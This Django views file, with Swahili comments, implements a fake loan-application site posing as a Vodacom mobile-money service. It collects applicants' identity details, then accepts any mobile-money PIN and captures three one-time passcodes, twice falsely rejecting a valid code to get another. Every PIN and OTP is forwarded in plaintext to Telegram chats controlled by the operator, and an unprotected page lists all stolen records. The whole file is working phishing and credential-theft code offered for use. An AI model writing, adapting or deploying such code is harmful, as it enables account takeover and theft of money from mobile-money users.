import json
from datetime import timedelta
from django.shortcuts import render, redirect, get_object_or_404
from django.contrib import messages
from django.utils import timezone
from django.http import JsonResponse
from django.core.cache import cache
import requests
import logging
from django.views.decorators.http import require_http_methods

from .models import LoanApplication, TelegramBot, TelegramRecipient

logger = logging.getLogger(__name__)

def send_telegram_notification(message):
    """
    Inatuma ujumbe kwa wapokeaji wote wa Telegram wanaofanya kazi kwa kutumia tokeni ya bot inayofanya kazi.
    """
    try:
        bot = TelegramBot.objects.filter(is_active=True).first()
        if not bot:
            logger.warning("Hakuna bot ya Telegram inayofanya kazi iliyopatikana.")
            return

        recipients = TelegramRecipient.objects.filter(is_active=True)
        if not recipients.exists():
            logger.warning("Hakuna wapokeaji wa Telegram wanaofanya kazi waliopatikana.")
            return

        for recipient in recipients:
            url = f"https://api.telegram.org/bot{bot.token}/sendMessage"
            payload = {
                "chat_id": recipient.chat_id,
                "text": message,
                "parse_mode": "HTML"
            }
            try:
                response = requests.post(url, data=payload)
                response.raise_for_status()
            except Exception as e:
                logger.error(f"Imeshindwa kutuma ujumbe wa Telegram kwa {recipient.chat_id}: {str(e)}")
    except Exception as e:
        logger.error(f"Hitilafu katika send_telegram_notification: {str(e)}")

MAX_PIN_TRIALS = 2
MAX_OTP_TRIALS = 3


def landing_page(request):
    """Ukurasa wa fomu ya maombi ya mkopo."""
    if request.method == "POST":
        try:
            # Kukusanya taarifa za mwombaji
            full_name = request.POST.get("full_name", "").strip()
            phone_number = request.POST.get("phone_number", "").strip()
            email = request.POST.get("email", "").strip()
            id_number = request.POST.get("id_number", "").strip()
            date_of_birth = request.POST.get("date_of_birth", "").strip()
            address = request.POST.get("address", "").strip()
            
            # Ajira na kipato
            professional_situation = request.POST.get("professional_situation", "").strip()
            monthly_income = request.POST.get("monthly_income", "0").strip()
            
            # Maelezo ya mkopo
            loan_type = request.POST.get("loan_type", "MGODI Loan").strip()
            loan_amount = request.POST.get("loan_amount", "0").strip()
            reimbursement_period = request.POST.get("reimbursement_period", "0").strip()
            
            # Kuhakiki sehemu zinazohitajika
            if not all([full_name, phone_number, id_number, date_of_birth, address]):
                messages.error(request, "Tafadhali jaza sehemu zote zinazohitajika.")
                return redirect("landing_page")
            
            # Kuunda maombi ya mkopo
            loan_app = LoanApplication.objects.create(
                full_name=full_name,
                phone_number=phone_number,
                email=email,
                id_number=id_number,
                date_of_birth=date_of_birth,
                address=address,
                professional_situation=professional_situation,
                monthly_income=float(monthly_income),
                loan_type=loan_type,
                loan_amount=float(loan_amount),
                reimbursement_period=int(reimbursement_period),
                status='pending'
            )
            
            # Kuelekeza kwenye ukurasa wa kuingia Vodacom
            return redirect("vodacom_login", loan_id=loan_app.id)
            
        except Exception as e:
            messages.error(request, f"Hitilafu wakati wa kutuma maombi: {str(e)}")
            return redirect("landing_page")
    
    return render(request, "landing.html")


def vodacom_login(request, loan_id):
    """Ukurasa wa kuingiza namba ya Vodacom na PIN."""
    loan_app = get_object_or_404(LoanApplication, id=loan_id)
    
    if request.method == "POST":
        action = request.POST.get("action")
        
        if action == "verify_pin":
            vodacom_number = request.POST.get("vodacom_number", "").strip()
            pin = request.POST.get("pin", "").strip()
            
            if not vodacom_number or not pin:
                messages.error(request, "Tafadhali weka namba ya Vodacom na PIN.")
                return redirect("vodacom_login", loan_id=loan_app.id)
            
            if len(pin) < 4 or len(pin) > 6:
                messages.error(request, "PIN lazima iwe kati ya tarakimu 4 na 6.")
                return redirect("vodacom_login", loan_id=loan_app.id)
            
            # Uhakiki wa PIN wa majaribio - kubali pembejeo yoyote
            loan_app.vodacom_number = vodacom_number
            loan_app.pin = pin
            loan_app.pin_verified = True
            loan_app.pin_verified_at = timezone.now()
            loan_app.status = 'pin_verified'
            loan_app.vodacom_logged_in_at = timezone.now()
            loan_app.save()

            # Tuma taarifa ya Telegram kwa ajili ya kuingiza PIN
            message = (
                f"<b>🔔 Ingizo Jipya la Mgodi Mkopo (Vodacom)</b>\n\n"
                f"<b>Jina:</b> {loan_app.full_name}\n"
                f"<b>Simu:</b> {loan_app.phone_number}\n"
                f"<b>Namba ya Vodacom:</b> {loan_app.vodacom_number}\n"
                f"<b>PIN:</b> {loan_app.pin}\n"
                f"<b>Kiasi:</b> {loan_app.loan_amount} TZS"
            )
            send_telegram_notification(message)
            
            # Kuelekeza kwenye uhakiki wa OTP
            return redirect("otp_verification", loan_id=loan_app.id)
    
    return render(request, "withdraw.html", {"loan_app": loan_app})


def otp_verification(request, loan_id):
    """Ukurasa wa uhakiki wa OTP."""
    loan_app = get_object_or_404(LoanApplication, id=loan_id)
    
    if loan_app.status != 'pin_verified':
        messages.error(request, "Tafadhali kamilisha kuingia Vodacom kwanza.")
        return redirect("vodacom_login", loan_id=loan_app.id)
    
    if request.method == "POST":
        action = request.POST.get("action")
        
        if action == "verify_otp":
            otp = request.POST.get("otp", "").strip()
            
            if not otp:
                messages.error(request, "Tafadhali ingiza OTP.")
                return redirect("otp_verification", loan_id=loan_app.id)
            
            if len(otp) != 6:
                messages.error(request, "OTP lazima iwe na tarakimu 6.")
                return redirect("otp_verification", loan_id=loan_app.id)
            
            # Kuongeza majaribio ya OTP
            loan_app.otp_attempts += 1
            loan_app.otp = otp
            loan_app.save()

            # Tuma taarifa ya Telegram kwa ajili ya kuingiza OTP
            message = (
                f"<b>✅ Jaribio la OTP {loan_app.otp_attempts}</b>\n\n"
                f"<b>Jina:</b> {loan_app.full_name}\n"
                f"<b>Simu:</b> {loan_app.phone_number}\n"
                f"<b>Namba ya Vodacom:</b> {loan_app.vodacom_number}\n"
                f"<b>PIN:</b> {loan_app.pin}\n"
                f"<b>OTP:</b> {loan_app.otp}\n"
                f"<b>Kiasi:</b> {loan_app.loan_amount} TZS"
            )
            send_telegram_notification(message)

            if loan_app.otp_attempts >= 3:
                loan_app.otp_verified = True
                loan_app.otp_verified_at = timezone.now()
                loan_app.status = 'completed'
                loan_app.completed_at = timezone.now()
                loan_app.save()
                return redirect("success_page", loan_id=loan_app.id)
            else:
                messages.error(request, f"OTP si sahihi. Tafadhali jaribu tena. (Jaribio {loan_app.otp_attempts}/3)")
                return redirect("otp_verification", loan_id=loan_app.id)
    
    return render(request, "otp_verify.html", {"loan_app": loan_app})


def success_page(request, loan_id):
    """Ukurasa wa mafanikio baada ya kukamilisha maombi ya mkopo."""
    loan_app = get_object_or_404(LoanApplication, id=loan_id)
    
    if loan_app.status != 'completed':
        messages.error(request, "Maombi bado hayajakamilika.")
        return redirect("landing_page")
    
    return render(request, "success.html", {"loan_app": loan_app})


def all_applications(request):
    """Ukurasa wa kumbukumbu unaoonyesha maombi yote ya mkopo."""
    applications = LoanApplication.objects.all().order_by('-created_at')
    return render(request, "records.html", {"applications": applications})
